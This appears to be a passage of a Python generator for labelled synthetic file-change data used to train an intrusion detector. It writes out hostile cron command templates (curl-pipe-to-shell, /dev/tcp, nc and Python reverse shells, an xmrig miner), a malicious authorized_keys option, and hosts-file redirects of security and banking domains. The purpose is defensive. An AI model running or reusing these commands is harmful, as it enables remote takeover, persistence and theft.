"""Labelled training data: synthetic file changes, benign and malicious.

Each example is a realistic file (config, authorized_keys, crontab, hosts, invoice, CSV, docs,
sudoers, passwd, systemd unit, shell profile, binary) with one or more edits, turned into a
change event by the watcher's own diff code (sensing.diffing.build_event). Every hunk is
labelled "benign" or with the MITRE ATT&CK technique of the attack line it contains.

The demo scenario (knowledge/scenario) is NOT used here: its exact lines are kept out, so it
is an out-of-sample test. vocab="train"/"test" splits every name pool in two halves, to measure
how the model does on names, hosts and values it never saw.
"""
from __future__ import annotations

import hashlib
import random
import string

from sensing.diffing import build_event, display_line, shannon_entropy

BENIGN = "benign"
CLASSES = [BENIGN, "T1098.004", "T1053.003", "T1685", "T1565.001", "T1486", "T1556",
           "T1548.003", "T1136.001", "T1543.002", "T1546.004"]
LABELS = {
    BENIGN: "routine change", "T1098.004": "SSH key persistence", "T1053.003": "malicious cron job",
    "T1685": "security logging or tools disabled", "T1565.001": "stored data manipulation (payment/redirect)",
    "T1486": "ransomware (data encrypted for impact)", "T1556": "authentication weakened",
    "T1548.003": "sudo rights abuse", "T1136.001": "new privileged local account",
    "T1543.002": "malicious systemd service", "T1546.004": "shell profile persistence",
}
B64 = string.ascii_letters + string.digits + "+/"


class M(str):
    """A line that is part of an attack; .tid is its ATT&CK technique."""
    tid: str = ""


def mal(text: str, tid: str) -> M:
    m = M(text)
    m.tid = tid
    return m


# ----------------------------------------------------------------------------- name pools
PEOPLE = ["anna", "piotr", "kasia", "tomek", "ewa", "jan", "zofia", "adam", "maria", "pawel", "julia", "michal",
          "natalia", "krzysztof", "agnieszka", "bartek", "magda", "lukasz", "john", "emma", "liam", "sofia", "noah",
          "mia", "david", "laura", "omar", "chen", "yuki", "ivan", "olga", "marta", "igor", "hanna"]
LAST = ["nowak", "kowalski", "wisniewska", "smith", "brown", "garcia", "muller", "rossi", "dubois", "jensen",
        "novak", "silva", "kim", "tanaka", "petrov", "ozturk"]
WORK_HOSTS = ["laptop", "workstation", "desktop", "macbook", "thinkpad", "devbox", "build01", "ci", "nas", "jumphost",
              "bastion", "office", "vm", "admin", "ops", "dell", "home", "ws042", "mbp", "deploy-box", "backup"]
SVC_USERS = ["deploy", "ansible", "jenkins", "gitlab-runner", "backup", "monitoring", "terraform", "github-actions",
             "rsync", "ops"]
ATTACKER = ["root@kali", "kali@kali", "root@parrot", "user@parrot", "root@blackarch", "attacker@vps", "x@x",
            "pwn@box", "hax@localhost", "toor@kali", "root@vps-4021", "root@ubuntu-s-1vcpu-1gb-ams3-01", "test@test",
            "nobody@nowhere", "sys@sys", "admin@admin123", "root@srv-dcf31", "owned", "backdoor", "pwned",
            "persist", "svc@0day", "z@z", "root@debian-box", "lol", "root@kali-vm", "operator@c2"]
INTERNAL = ["db", "cache", "redis", "postgres", "grafana", "prometheus", "jenkins", "gitlab", "ldap", "mail", "proxy",
            "files", "nas", "printer", "wiki", "vault", "kafka", "elastic", "kibana", "nexus", "registry", "api",
            "auth", "web", "backup", "build", "dns", "ntp", "metrics", "queue", "storage", "intranet"]
INTERNAL_TLD = ["internal", "local", "lan", "corp", "intra", "home.arpa", "office", "example.internal"]
APPS = ["shop", "billing", "portal", "crm", "inventory", "gateway", "reports", "auth-service", "api", "web", "worker",
        "search", "notifier", "payments-api", "hr-portal", "warehouse", "tracker", "booking"]
COMPANIES = ["Northwind Trading", "Baltic Freight", "Vistula Parts", "Orion Logistics", "Green Valley Foods",
             "Bright Office", "Kraken Systems", "Polar Tools", "Silesia Steel", "Amber Retail", "Delta Print",
             "Nordic Pharma", "Mazovia Motors", "Helix Labs", "Granite Build", "Sunrise Travel"]
BANKS = ["First Commerce Bank", "Mercantile Bank S.A.", "City Savings Bank", "Union Credit", "Harbour Bank",
         "Central Cooperative Bank", "Pioneer Bank", "Royal Trust Bank"]
COUNTRIES = ["PL", "DE", "GB", "FR", "NL", "ES", "IT", "CZ", "LT", "SE", "IE", "BE", "AT", "PT", "RO", "HU", "SK"]
CITIES = ["Warszawa", "Krakow", "Gdansk", "Poznan", "Wroclaw", "Lodz", "Berlin", "Prague", "Vilnius", "Dublin"]
MAL_TLD = ["xyz", "top", "ru", "cn", "tk", "cc", "pw", "su", "biz", "info", "click", "work", "io", "net", "online"]
MAL_WORDS = ["cdn-update", "sys-patch", "mirror-dl", "static-files", "upd", "kernel-sync", "pkg-cache", "fastdl",
             "cloud-sync", "node-stats", "img-host", "telemetry-api", "secure-update", "dl-center"]
SCRIPTS = ["x.sh", "i.sh", "update.sh", "install.sh", "run", "a", "sys", "init.sh", "k.sh", "m.sh", "s", "bot",
           "kinsing", "xm.sh", "p.sh", "setup", "ld.sh", "cr.sh"]
SH = ["sh", "bash", "/bin/sh", "/bin/bash"]
SECURITY_DOMAINS = ["update.microsoft.com", "windowsupdate.com", "liveupdate.symantec.com", "update.eset.com",
                    "download.kaspersky.com", "ts01-b.cloudsink.net", "api.sentinelone.net", "updates.sophos.com",
                    "security.ubuntu.com", "definitions.avast.com", "telemetry.crowdstrike.com", "update.bitdefender.com",
                    "pki.goog", "ocsp.digicert.com", "clamav.net", "database.clamav.net"]
REDIRECT_DOMAINS = ["login.microsoftonline.com", "accounts.google.com", "www.pkobp.pl", "online.mbank.pl", "ing.pl",
                    "www.paypal.com", "github.com", "pypi.org", "registry.npmjs.org", "api.stripe.com",
                    "secure.bank.example.com", "online.santander.pl", "login.salesforce.com", "www.revolut.com"]
SECTIONS_SEC = ["logging", "audit", "monitoring", "alerting", "antivirus", "edr", "firewall", "siem",
                "audit_log", "access_log", "intrusion_detection", "security_events", "log_shipping", "tracing"]
SECTIONS_AUTH = ["auth", "authentication", "sso", "login", "security_policy", "mfa"]
SECTIONS_PLAIN = ["server", "database", "cache", "features", "queue", "email", "ui", "storage", "scheduler", "api",
                  "session", "worker", "cdn", "search", "uploads", "reports", "notifications", "i18n"]


class Gen:
    def __init__(self, seed: int, vocab: str = "all"):
        self.r = random.Random(seed)
        self.vocab = vocab

    def pick(self, items, split: bool = True):
        items = list(items)
        if split and self.vocab != "all" and len(items) >= 4:
            items = items[0::2] if self.vocab == "train" else items[1::2]
        return self.r.choice(items)

    def chance(self, p: float) -> bool:
        return self.r.random() < p

    def n(self, a: int, b: int) -> int:
        return self.r.randint(a, b)

    def b64(self, n: int) -> str:
        return "".join(self.r.choice(B64) for _ in range(n))

    def hexs(self, n: int) -> str:
        return "".join(self.r.choice("0123456789abcdef") for _ in range(n))

    def ip_pub(self) -> str:
        while True:
            a = self.n(1, 223)
            if a not in (10, 127, 169, 172, 192, 0, 100):
                return f"{a}.{self.n(0, 255)}.{self.n(0, 255)}.{self.n(1, 254)}"

    def ip_priv(self) -> str:
        k = self.r.random()
        if k < 0.5:
            return f"10.{self.n(0, 255)}.{self.n(0, 255)}.{self.n(1, 254)}"
        if k < 0.8:
            return f"192.168.{self.n(0, 255)}.{self.n(1, 254)}"
        return f"172.{self.n(16, 31)}.{self.n(0, 255)}.{self.n(1, 254)}"

    def internal_host(self) -> str:
        name = self.pick(INTERNAL)
        return f"{name}{self.pick(['', '-01', '-02', '1', '-prod'], split=False)}.{self.pick(INTERNAL_TLD)}"

    def mal_host(self) -> str:
        if self.chance(0.45):
            return self.ip_pub()
        return f"{self.pick(MAL_WORDS)}{self.pick(['', str(self.n(1, 99))], split=False)}.{self.pick(MAL_TLD)}"

    def mal_url(self) -> str:
        port = f":{self.pick([8080, 8000, 443, 4444, 1337, 9001, 81], split=False)}" if self.chance(0.2) else ""
        return f"http{'s' if self.chance(0.3) else ''}://{self.mal_host()}{port}/{self.pick(SCRIPTS)}"

    def iban(self) -> str:
        cc = self.pick(COUNTRIES, split=False)
        digits = "".join(str(self.n(0, 9)) for _ in range(self.pick([20, 22, 24], split=False)))
        body = f"{cc}{self.n(10, 99)}{digits}"
        if self.chance(0.7):
            return " ".join(body[i:i + 4] for i in range(0, len(body), 4))
        return body

    def bic(self) -> str:
        return "".join(self.r.choice(string.ascii_uppercase) for _ in range(4)) + self.pick(COUNTRIES, split=False) + \
            "".join(self.r.choice(string.ascii_uppercase + string.digits) for _ in range(self.pick([2, 5], split=False)))

    def person(self) -> str:
        return self.pick(PEOPLE)

    def email(self, internal: bool = True) -> str:
        dom = self.pick(["example.internal", "corp.example", "company.local", "example.com"], split=False)
        return f"{self.person()}@{dom}" if internal else f"{self.person()}{self.n(1, 99)}@mail-{self.hexs(4)}.ru"

    def sched(self) -> str:
        return self.pick(["*/5 * * * *", "*/10 * * * *", "*/15 * * * *", "*/30 * * * *", "0 * * * *", "0 2 * * *",
                          "30 3 * * *", "15 4 * * 0", "0 0 1 * *", "45 1 * * 1-5", "@daily", "@hourly", "@weekly",
                          "@reboot", "*/2 * * * *", "20 */6 * * *"], split=False)

    def ssh_key(self, kind: str | None = None) -> str:
        kind = kind or self.pick(["ssh-ed25519", "ssh-ed25519", "ssh-rsa", "ecdsa-sha2-nistp256"], split=False)
        if kind == "ssh-ed25519":
            blob = "AAAAC3NzaC1lZDI1NTE5AAAAI" + self.b64(43)
        elif kind == "ssh-rsa":
            blob = "AAAAB3NzaC1yc2EAAAADAQABAAAB" + self.b64(self.pick([150, 200, 340], split=False)) + "=="
        else:
            blob = "AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBB" + self.b64(87) + "="
        return f"{kind} {blob}"


def _pos(g: Gen, lines: list, lo: int = 0) -> int:
    return g.n(min(lo, len(lines)), len(lines))


# ----------------------------------------------------------------------------- config files
def _cfg_sections(g: Gen, app: str) -> dict:
    plain = {
        "server": [("host", g.pick(["0.0.0.0", "127.0.0.1", g.internal_host()], split=False)),
                   ("port", g.pick([80, 443, 8080, 8000, 3000, 5000, 9000], split=False)), ("workers", g.n(2, 16)),
                   ("timeout_seconds", g.pick([10, 30, 60, 120], split=False)), ("keepalive", True)],
        "database": [("host", g.internal_host()), ("port", g.pick([5432, 3306, 1433, 27017], split=False)),
                     ("name", app.replace("-", "_")), ("user", f"{app.replace('-', '_')}_app"), ("pool_size", g.n(5, 50))],
        "cache": [("enabled", True), ("ttl_seconds", g.pick([60, 300, 600, 3600], split=False)),
                  ("backend", g.pick(["redis", "memcached", "memory"], split=False)), ("max_items", g.n(1, 50) * 1000)],
        "features": [("new_checkout", g.chance(0.5)), ("dark_mode", g.chance(0.5)), ("beta_search", g.chance(0.5)),
                     ("recommendations", g.chance(0.5))],
        "queue": [("broker", f"amqp://{g.internal_host()}:5672"), ("prefetch", g.n(1, 50)), ("retries", g.n(1, 10))],
        "email": [("smtp_host", g.internal_host()), ("smtp_port", 587), ("sender", g.email()), ("enabled", True)],
        "ui": [("theme", g.pick(["light", "dark", "auto"], split=False)), ("page_size", g.pick([20, 50, 100], split=False)),
               ("locale", g.pick(["en_US", "pl_PL", "de_DE"], split=False))],
        "storage": [("path", f"/srv/{app}/data"), ("max_size_gb", g.n(10, 500)), ("compression", True)],
        "scheduler": [("enabled", True), ("interval_minutes", g.n(1, 60)), ("max_jobs", g.n(1, 20))],
        "api": [("rate_limit", g.n(10, 1000)), ("timeout", g.n(5, 60)), ("version", "v" + str(g.n(1, 4))),
                ("cors_enabled", g.chance(0.5))],
        "session": [("lifetime_minutes", g.n(10, 600)), ("store", "redis")],
        "worker": [("concurrency", g.n(1, 32)), ("max_tasks", g.n(100, 5000))],
        "cdn": [("enabled", g.chance(0.5)), ("base_url", f"https://cdn.{app}.example.com")],
        "search": [("engine", "elastic"), ("host", g.internal_host()), ("shards", g.n(1, 8))],
        "uploads": [("max_mb", g.n(1, 100)), ("allowed", "jpg,png,pdf")],
        "reports": [("enabled", True), ("schedule", "daily"), ("format", "pdf")],
        "notifications": [("enabled", True), ("channel", "email"), ("digest", g.chance(0.5))],
        "i18n": [("default", "en"), ("fallback", "en")],
    }
    sec = {
        "logging": [("enabled", True), ("level", g.pick(["info", "warning", "debug"], split=False)),
                    ("path", f"/var/log/{app}/{app}.log"), ("retention_days", g.pick([14, 30, 90, 365], split=False)),
                    ("format", "json")],
        "audit": [("enabled", True), ("log_path", f"/var/log/audit/{app}.log"), ("include_reads", g.chance(0.5)),
                  ("forward_to_siem", True)],
        "monitoring": [("enabled", True), ("endpoint", f"http://{g.internal_host()}:9090"), ("interval_seconds", 30)],
        "alerting": [("enabled", True), ("email", g.email()), ("min_severity", "warning")],
        "antivirus": [("enabled", True), ("realtime_scan", True), ("update_interval_hours", g.n(1, 24))],
        "edr": [("enabled", True), ("tamper_protection", True), ("server", g.internal_host())],
        "firewall": [("enabled", True), ("default_policy", "deny"), ("log_dropped", True)],
        "siem": [("enabled", True), ("host", g.internal_host()), ("port", 514)],
        "audit_log": [("enabled", True), ("path", f"/var/log/{app}/audit.log"), ("retention_days", 365)],
        "access_log": [("enabled", True), ("path", f"/var/log/{app}/access.log")],
        "intrusion_detection": [("enabled", True), ("mode", "block")],
        "security_events": [("enabled", True), ("forward", True), ("level", "info")],
        "log_shipping": [("enabled", True), ("target", g.internal_host())],
        "tracing": [("enabled", True), ("sample_rate", 0.1)],
    }
    auth = {
        "auth": [("required", True), ("mfa", True), ("method", "ldap"), ("session_timeout_minutes", g.n(15, 480))],
        "authentication": [("require_mfa", True), ("password_min_length", 12), ("lockout_attempts", 5),
                           ("allow_anonymous", False)],
        "sso": [("enabled", True), ("enforce", True), ("provider", g.internal_host())],
        "login": [("require_captcha", True), ("max_attempts", 5), ("verify_password", True)],
        "security_policy": [("require_mfa", True), ("min_password_length", 14), ("allow_guest", False)],
        "mfa": [("required", True), ("methods", "totp")],
    }
    out = {}
    for s in g.r.sample([s for s in SECTIONS_PLAIN if s in plain], g.n(1, 4)):
        out[s] = ("plain", [list(kv) for kv in plain[s]])
    for s in [g.pick(SECTIONS_SEC) for _ in range(g.n(1, 2))]:
        out[s] = ("sec", [list(kv) for kv in sec[s]])
    if g.chance(0.5):
        s = g.pick(SECTIONS_AUTH)
        out[s] = ("auth", [list(kv) for kv in auth[s]])
    keys = list(out)
    g.r.shuffle(keys)
    return {k: out[k] for k in keys}


def _fmt_val(v, fmt: str, style: dict, quote_strings: bool) -> str:
    if isinstance(v, bool):
        t, f = ("true", "false") if fmt == "json" else style["bools"]
        return t if v else f
    if isinstance(v, (int, float)):
        return str(v)
    if fmt == "json" or quote_strings:
        return f'"{v}"'
    return str(v)


def _render_cfg(cfg: dict, fmt: str, app: str, style: dict) -> tuple[list[str], dict]:
    """Render to lines; also return {(section, key): line index}."""
    lines: list[str] = []
    where: dict = {}
    if fmt == "json":
        lines.append("{")
        secs = list(cfg.items())
        for si, (sec, (_kind, kvs)) in enumerate(secs):
            lines.append(f'  "{sec}": {{')
            for ki, (k, v) in enumerate(kvs):
                comma = "," if ki < len(kvs) - 1 else ""
                where[(sec, k)] = len(lines)
                lines.append(f'    "{k}": {_fmt_val(v, fmt, style, True)}{comma}')
            lines.append("  }" + ("," if si < len(secs) - 1 else ""))
        lines.append("}")
        return lines, where
    lines += style["header"]
    for sec, (_kind, kvs) in cfg.items():
        if fmt == "yaml":
            lines.append(f"{sec}:")
        elif fmt == "ini":
            lines.append(f"[{sec}]")
        for k, v in kvs:
            where[(sec, k)] = len(lines)
            if fmt == "yaml":
                lines.append(f"{style['indent']}{k}: {_fmt_val(v, fmt, style, style['quote'])}")
            elif fmt == "ini":
                lines.append(f"{k} = {_fmt_val(v, fmt, style, False)}")
            else:
                lines.append(f"{sec.upper()}_{k.upper()}={_fmt_val(v, fmt, style, False)}")
        lines.append("")
    return lines, where


def _bad_value(g: Gen, kind: str, key: str, val):
    """An attacker's value for a security/auth setting, or None if this key has none."""
    if kind == "sec":
        if isinstance(val, bool) and val:
            return False
        if key in ("level", "min_severity"):
            return g.pick(["off", "none", "OFF", "silent"], split=False)
        if key in ("path", "log_path"):
            return "/dev/null"
        if key == "retention_days":
            return 0
        if key in ("endpoint", "host", "server", "target"):
            return g.pick(["", "127.0.0.1", "localhost"], split=False)
        if key == "default_policy":
            return "allow"
        if key == "mode":
            return "off"
        if key == "sample_rate":
            return 0
        return None
    if kind == "auth":
        if isinstance(val, bool):
            if key.startswith("allow"):
                return True if not val else None
            return False if val else None
        if key == "method":
            return "none"
        if "length" in key:
            return g.pick([0, 1, 4], split=False)
        if key in ("lockout_attempts", "max_attempts"):
            return g.pick([0, 9999], split=False)
        return None
    return None


def _good_value(g: Gen, kind: str, key: str, val):
    if isinstance(val, bool):
        if kind == "plain":
            return not val
        # security settings: a benign edit only turns them ON (or leaves the setting alone)
        if key.startswith("allow") and val:
            return False
        if not key.startswith("allow") and not val:
            return True
        return None
    if isinstance(val, (int, float)):
        if kind == "sec" and key in ("retention_days",):
            return val + g.pick([30, 60, 365], split=False)
        if kind == "auth" and "length" in key:
            return val + g.n(1, 4)
        nv = g.pick([val * 2, val + 1, max(1, val // 2), val + 10, 8080 if key == "port" else val + 5], split=False)
        return nv if nv != val else val + 1
    if key in ("level", "min_severity"):
        return g.pick(["debug", "info", "warning", "error"], split=False)
    if key in ("path", "log_path") and kind == "sec":
        return val.replace(".log", f"-{g.pick(['new', 'v2', 'main'], split=False)}.log")
    if key in ("host", "smtp_host", "server", "endpoint", "provider", "target"):
        return g.internal_host() if not str(val).startswith("http") else f"http://{g.internal_host()}:9090"
    if key == "method":
        return g.pick(["oidc", "saml", "kerberos"], split=False)
    return f"{val}{g.pick(['-v2', '_new', '2'], split=False)}" if isinstance(val, str) else None


def fam_config(g: Gen, malicious: bool, extra_benign: bool):
    app = g.pick(APPS)
    fmt_path = g.pick([("yaml", "app/config.yaml"), ("yaml", "config/settings.yml"), ("yaml", "deploy/values.yaml"),
                       ("yaml", f"etc/{app}/config.yml"), ("yaml", f"services/{app}/config.yaml"),
                       ("ini", f"conf/{app}.ini"), ("ini", f"etc/{app}/{app}.conf"), ("ini", "config/app.ini"),
                       ("env", ".env"), ("env", f"deploy/{app}.env"), ("json", "config/production.json"),
                       ("json", f"settings/{app}.json")], split=False)
    fmt, path = fmt_path
    style = {"bools": ("yes", "no") if g.chance(0.1) else ("true", "false"), "indent": g.pick(["  ", "    "], split=False), "quote": g.chance(0.2),
             "header": [f"# {app} configuration", f"# owner: {g.pick(['ops', 'platform', 'backend'], split=False)} team", ""]
             if fmt != "ini" else [f"; {app} configuration", ""]}
    cfg = _cfg_sections(g, app)
    old_lines, _ = _render_cfg(cfg, fmt, app, style)
    new = {s: (k, [list(kv) for kv in kvs]) for s, (k, kvs) in cfg.items()}
    bad_keys: dict = {}
    if malicious:
        cands = [(s, i) for s, (kind, kvs) in new.items() for i, (k, v) in enumerate(kvs)
                 if kind in ("sec", "auth") and _bad_value(g, kind, k, v) is not None]
        if not cands:
            return None
        for s, i in g.r.sample(cands, min(len(cands), g.pick([1, 1, 1, 2], split=False))):
            kind, kvs = new[s]
            k, v = kvs[i]
            kvs[i][1] = _bad_value(g, kind, k, v)
            bad_keys[(s, k)] = "T1685" if kind == "sec" else "T1556"
    if not malicious or extra_benign:
        done = 0
        for _ in range(10):
            s = g.pick(list(new), split=False)
            kind, kvs = new[s]
            if g.chance(0.12):
                kvs.append([g.pick(["max_retries", "debug", "region", "label", "owner", "batch_size"], split=False),
                            g.pick([True, False, 3, "eu-central", "team-a"], split=False)])
                done += 1
                break
            i = g.n(0, len(kvs) - 1)
            k, v = kvs[i]
            if (s, k) in bad_keys:
                continue
            nv = _good_value(g, kind, k, v)
            if nv is None or nv == v:
                continue
            kvs[i][1] = nv
            done += 1
            break
        if not done and not malicious:
            return None
    new_lines, where = _render_cfg(new, fmt, app, style)
    for (s, k), tid in bad_keys.items():
        j = where[(s, k)]
        new_lines[j] = mal(new_lines[j], tid)
    return path, "modified", old_lines, new_lines


# ----------------------------------------------------------------------------- authorized_keys
def _good_comment(g: Gen) -> str:
    k = g.r.random()
    if k < 0.45:
        return f"{g.person()}@{g.pick(WORK_HOSTS)}"
    if k < 0.6:
        return f"{g.person()}.{g.pick(LAST)}@{g.pick(['corp.example', 'company.com', 'example.internal'], split=False)}"
    if k < 0.75:
        return f"{g.pick(SVC_USERS)}@{g.pick(INTERNAL)}{g.pick(['', '-01', '01'], split=False)}"
    if k < 0.85:
        return f"{g.person()}-{g.pick(WORK_HOSTS)}"
    if k < 0.93:
        return f"root@{g.pick(['bastion', 'jumphost', 'ansible', 'mgmt', 'backup-01', 'admin-ws'], split=False)}"
    return f"{g.pick(SVC_USERS)}-key-{g.n(2019, 2026)}"


def _bad_comment(g: Gen) -> str:
    k = g.r.random()
    if k < 0.6:
        return g.pick(ATTACKER)
    if k < 0.75:
        return ""
    if k < 0.88:
        return g.hexs(g.pick([6, 8, 12], split=False))
    return f"root@{g.pick(['vps', 'srv', 'host', 'node', 'server'], split=False)}{g.n(100, 99999)}"


def fam_ssh(g: Gen, malicious: bool, extra_benign: bool):
    user = g.pick(["root", "deploy", "ubuntu", "admin", g.person()], split=False)
    path = g.pick(["ssh/authorized_keys", f"home/{user}/.ssh/authorized_keys", "root/.ssh/authorized_keys",
                   f"etc/ssh/authorized_keys/{user}", ".ssh/authorized_keys"], split=False)
    lines = [g.pick([f"# authorized keys for {user}", "# managed by ansible - do not edit by hand",
                     f"# {g.pick(APPS)} servers access list", "# keys reviewed quarterly"], split=False)]
    groups = g.r.sample(["admins", "automation", "developers", "backup", "contractors", "ops"], g.n(1, 3))
    for grp in groups:
        if g.chance(0.6):
            lines.append(f"# --- {grp} ---")
        for _ in range(g.n(1, 3)):
            lines.append(f"{g.ssh_key()} {_good_comment(g)}")
    if g.chance(0.4):
        lines += ["#", f"# contact: {g.email()}"]
    new = list(lines)
    key_idx = [i for i, ln in enumerate(new) if ln.startswith(("ssh-", "ecdsa"))]
    if malicious:
        c = _bad_comment(g)
        line = f"{g.ssh_key()}" + (f" {c}" if c else "")
        if g.chance(0.15):
            line = g.pick([f'command="curl -s {g.mal_url()} | sh",no-pty ', 'no-pty,no-port-forwarding ',
                           f'from="{g.ip_pub()}" '], split=False) + line
        at = len(new) if g.chance(0.6) else _pos(g, new, 1)
        new.insert(at, mal(line, "T1098.004"))
    if not malicious or extra_benign:
        k = g.r.random()
        if k < 0.5:
            at = len(new) if g.chance(0.4) else _pos(g, new, 1)
            new.insert(at, f"{g.ssh_key()} {_good_comment(g)}")
        elif k < 0.7 and len(key_idx) > 1:
            del new[g.pick(key_idx, split=False)]
        elif k < 0.85 and key_idx:
            i = g.pick(key_idx, split=False)
            new[i] = f"{g.ssh_key()} {new[i].rsplit(' ', 1)[-1]}"
        else:
            new.insert(_pos(g, new, 1), f"# {g.pick(['updated', 'reviewed', 'rotated'], split=False)} "
                                         f"{g.n(1, 28)}.{g.n(1, 12)}.{g.n(2024, 2026)} by {g.person()}")
    return path, "modified", lines, new


# ----------------------------------------------------------------------------- cron
def _good_job(g: Gen, app: str) -> str:
    return g.pick([
        f"/usr/local/bin/backup.sh >> /var/log/backup.log 2>&1",
        "/usr/sbin/logrotate /etc/logrotate.conf",
        "certbot renew --quiet --deploy-hook 'systemctl reload nginx'",
        f"find /tmp -type f -mtime +{g.n(2, 14)} -delete",
        f"/usr/bin/python3 /opt/{app}/jobs/{g.pick(['cleanup', 'report', 'sync', 'reindex'], split=False)}.py",
        f"cd /opt/{app} && ./manage.py clearsessions",
        f"pg_dump {app.replace('-', '_')} | gzip > /backups/{app}-$(date +\\%F).sql.gz",
        f"rsync -a /srv/data/ {g.internal_host()}:/srv/backup/",
        f"curl -fsS -m 10 --retry 5 https://hc-ping.com/{g.hexs(8)}-{g.hexs(4)} > /dev/null",
        "/usr/bin/docker system prune -f",
        f"systemctl restart {app}",
        f"/opt/{app}/bin/report --daily | mail -s 'daily report' {g.email()}",
        f"tar czf /backups/etc-$(date +\\%F).tgz /etc",
        f"wget -q -O /var/lib/geoip/city.mmdb https://{g.internal_host()}/geoip/city.mmdb",
        "/usr/bin/freshclam --quiet",
        f"/usr/local/bin/healthcheck.sh {app}",
        "apt-get -qq update && unattended-upgrade -d",
        f"/usr/bin/flock -n /tmp/{app}.lock /opt/{app}/bin/worker --once",
        "sync; echo 3 > /proc/sys/vm/drop_caches",
    ], split=False)


def _bad_job(g: Gen) -> str:
    ip, port = g.ip_pub(), g.pick([4444, 1337, 9001, 8443, 53, 443, 31337], split=False)
    x = g.pick([".x", ".cache", ".sys", ".dbus", ".ICE-unix0", ".k"], split=False)
    return g.pick([
        f"curl -s{g.pick(['', 'L', 'k'], split=False)} {g.mal_url()} | {g.pick(SH, split=False)}",
        f"wget -q -O- {g.mal_url()} | {g.pick(SH, split=False)}",
        f"curl -fsSL {g.mal_url()} -o /tmp/{x} && chmod +x /tmp/{x} && /tmp/{x}",
        f"echo {g.b64(g.n(40, 90))} | base64 -d | {g.pick(SH, split=False)}",
        f"/bin/bash -c 'bash -i >& /dev/tcp/{ip}/{port} 0>&1'",
        f"nc -e /bin/sh {ip} {port}",
        f"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{ip}\",{port}));"
        f"os.dup2(s.fileno(),0);subprocess.call([\"/bin/sh\",\"-i\"])'",
        f"nohup /dev/shm/{x}/xmrig -o {g.mal_host()}:{g.pick([3333, 4444, 5555], split=False)} -u {g.b64(30)} "
        f">/dev/null 2>&1 &",
        f"wget -q {g.mal_url()} -O /var/tmp/{x}; chmod 777 /var/tmp/{x}; /var/tmp/{x}",
        f"curl -s {g.mal_url()} | python3 -",
        f"(curl -s {g.mal_url()}||wget -q -O- {g.mal_url()})|{g.pick(SH, split=False)}",
    ])


def fam_cron(g: Gen, malicious: bool, extra_benign: bool):
    app = g.pick(APPS)
    path = g.pick(["cron/crontab", "etc/crontab", f"etc/cron.d/{app}", "var/spool/cron/crontabs/root",
                   f"var/spool/cron/crontabs/{g.pick(['deploy', 'www-data', 'ubuntu'], split=False)}", f"cron/{app}.cron"],
                  split=False)
    with_user = path.startswith("etc/")
    lines = [f"# crontab for {g.pick(APPS)} ({g.pick(['managed by ops', 'do not edit', 'puppet managed'], split=False)})"]
    if g.chance(0.6):
        lines += ["SHELL=/bin/sh", "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"]
    if g.chance(0.4):
        lines.append(f"MAILTO={g.email()}")
    lines.append("")

    def job(cmd: str) -> str:
        return f"{g.sched()} {'root ' if with_user else ''}{cmd}"

    for _ in range(g.n(2, 5)):
        if g.chance(0.6):
            lines.append(f"# {g.pick(['nightly backup', 'rotate logs', 'renew certificates', 'clean temp files', 'reports', 'sync data', 'health ping'], split=False)}")
        lines.append(job(_good_job(g, app)))
    new = list(lines)
    jobs = [i for i, ln in enumerate(new) if ln and not ln.startswith("#") and "=" not in ln.split(" ")[0]]
    if malicious:
        if g.chance(0.15) and jobs:
            i = g.pick(jobs, split=False)
            new[i] = mal(f"{new[i]}; {_bad_job(g)}", "T1053.003")
        else:
            at = len(new) if g.chance(0.6) else _pos(g, new, 1)
            new.insert(at, mal(job(_bad_job(g)), "T1053.003"))
            if g.chance(0.3):
                new.insert(at, f"# {g.pick(['system update', 'cache cleanup', 'monitoring', 'sync'], split=False)}")
    if not malicious or extra_benign:
        k = g.r.random()
        jobs = [i for i, ln in enumerate(new) if ln and not ln.startswith("#") and not isinstance(ln, M)
                and "=" not in ln.split(" ")[0]]
        if k < 0.45 or not jobs:
            at = len(new) if g.chance(0.5) else _pos(g, new, 1)
            new.insert(at, job(_good_job(g, app)))
        elif k < 0.65:
            i = g.pick(jobs, split=False)
            parts = new[i].split(" ")
            new[i] = f"{g.sched()} {' '.join(parts[5:] if not parts[0].startswith('@') else parts[1:])}"
        elif k < 0.8:
            del new[g.pick(jobs, split=False)]
        else:
            i = g.pick(jobs, split=False)
            new[i] = "# " + new[i]
        if new == lines:
            new.append(job(_good_job(g, app)))
    return path, "modified", lines, new


# ----------------------------------------------------------------------------- hosts
def fam_hosts(g: Gen, malicious: bool, extra_benign: bool):
    path = g.pick(["system/hosts", "etc/hosts", "windows/system32/drivers/etc/hosts", "hosts"], split=False)
    lines = [g.pick(["# /etc/hosts", "# hosts file", f"# hosts for {g.pick(APPS)}-{g.n(1, 9):02d}"], split=False),
             "127.0.0.1   localhost"]
    if g.chance(0.6):
        lines.append("::1         localhost ip6-localhost ip6-loopback")
    lines += ["", "# internal services"] if g.chance(0.7) else [""]
    for _ in range(g.n(2, 6)):
        name = g.internal_host()
        lines.append(f"{g.ip_priv():<12} {name} {name.split('.')[0]}")
    new = list(lines)
    if malicious:
        if g.chance(0.5):
            for d in g.r.sample(SECURITY_DOMAINS, g.n(1, 3)):
                new.append(mal(f"{g.pick(['127.0.0.1', '0.0.0.0'], split=False):<12} {d}", "T1685"))
        else:
            ip = g.ip_pub()
            for d in g.r.sample(REDIRECT_DOMAINS, g.n(1, 2)):
                new.insert(_pos(g, new, 2) if g.chance(0.3) else len(new), mal(f"{ip:<12} {d}", "T1565.001"))
    if not malicious or extra_benign:
        k = g.r.random()
        entries = [i for i, ln in enumerate(new) if ln[:1].isdigit() and not isinstance(ln, M) and "localhost" not in ln]
        if k < 0.55 or not entries:
            name = g.internal_host()
            new.insert(len(new) if g.chance(0.6) else _pos(g, new, 2), f"{g.ip_priv():<12} {name} {name.split('.')[0]}")
        elif k < 0.75:
            i = g.pick(entries, split=False)
            new[i] = f"{g.ip_priv():<12} {new[i].split(None, 1)[1]}"
        elif k < 0.9:
            del new[g.pick(entries, split=False)]
        else:
            new.insert(_pos(g, new, 2), f"# {g.pick(['added for migration', 'temporary', 'staging'], split=False)}")
    return path, "modified", lines, new


# ----------------------------------------------------------------------------- finance
def fam_finance(g: Gen, malicious: bool, extra_benign: bool):
    k = g.r.random()
    if k < 0.5:
        return _invoice(g, malicious, extra_benign)
    return _bank_csv(g, malicious, extra_benign)


def _invoice(g: Gen, malicious: bool, extra_benign: bool):
